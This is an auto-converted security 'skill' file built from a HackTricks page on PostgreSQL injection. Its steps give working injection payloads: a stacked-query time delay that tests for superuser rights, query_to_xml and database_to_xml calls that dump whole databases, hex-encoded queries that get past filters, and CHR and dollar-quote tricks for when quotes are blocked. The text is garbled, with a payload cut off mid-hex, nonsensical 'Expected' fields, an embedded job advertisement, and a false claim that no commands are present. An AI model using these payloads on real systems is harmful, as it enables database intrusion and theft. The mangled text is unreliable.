---
id: challenge-postgresql-injection-02a11a
name: PostgreSQL injection
description: The PostgreSQL module dblink offers capabilities for connecting to other PostgreSQL instances and executing TCP connections. These features, combined with the COPY FROM functionality, enable actions like privilege escalation, port scanning, and NTLM challenge response capture. For detailed methods on executing these attacks check how to perform these attacks.
category: misc
triggers: [postgresql injection, encoding, unknown, postgresql, injection]
tools: [strings, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-775511ef8f25
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# PostgreSQL injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-775511ef8f25.json` (`TECH-EC4244199A608DF9`)
**Source validation:** `imported`

## When to use

- PostgreSQL injection
- encoding
- Unknown

## Steps

### 1. Stacked Queries

Remember that postgresql support stacked queries, but several application will throw an error if 2 responses are returned when expecting just 1. But, you can still abuse the stacked queries via Time injection: Documented artifact: id=1; select pg_sleep(10);-- - 1; SELECT case when (SELECT current_setting('is_superuser'))='on' then pg_sleep(10) end;-- -

**Expected:** returned when expecting just 1.

### 2. XML tricks

query\_to\_xml This function will return all the data in XML format in just one file. It's ideal if you want to dump a lot of data in just 1 row: database\_to\_xml This function will dump the whole database in XML format in just 1 row (be careful if the database is very big as you may DoS it or even your own client): Documented artifact: SELECT query_to_xml('select * from pg_user',true,true,'');

**Expected:** return all the data in XML format in just one file.

### 3. XML tricks (command 2)

query\_to\_xml This function will return all the data in XML format in just one file. It's ideal if you want to dump a lot of data in just 1 row: database\_to\_xml This function will dump the whole database in XML format in just 1 row (be careful if the database is very big as you may DoS it or even your own client): Documented artifact: SELECT database_to_xml(true,true,'');

**Expected:** return all the data in XML format in just one file.

### 4. Strings in Hex

If you can run queries passing them inside a string (for example using the query_to_xml function). You can use the convert\_from to pass the string as hex and bypass filters this way: {% code overflow="wrap" %} Documented artifact: select encode('select cast(string_agg(table_name, '','') as int) from information_schema.tables', 'hex'), convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573', 'UTF8'); # Bypass via stacked queries + error based + query_to_xml with hex ;select query_to_xml(convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696e74292066726f6d20696e666f726d6174696f6e5f736368656d612e7461626c6573','UTF8'),true,true,'')-- -h # Bypass via boolean + error based + query_to_xml with hex 1 or '1' = (query_to_xml(convert_from('\x73656c656374206361737428737472696e675f616767287461626c655f6e616d652c20272c272920617320696

### 5. Forbidden quotes

If cannot use quotes for your payload you could bypass this with CHR for basic clauses (_character concatenation only works for basic queries such as SELECT, INSERT, DELETE, etc. It does not work for all SQL statements_): Or with $. This queries return the same results: If you are interested in hacking career and hack the unhackable - we are hiring! (_fluent polish written and spoken required_). {% embed url="https://www.stmcyber.com/careers" %} Learn AWS hacking from zero to hero with htARTE (H

**Expected:** SELECT CHR(65) || CHR(87) || CHR(65) || CHR(69); ... SELECT 'hacktricks'; SELECT $$hacktricks$$; SELECT $TAG$hacktricks$TAG$;

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
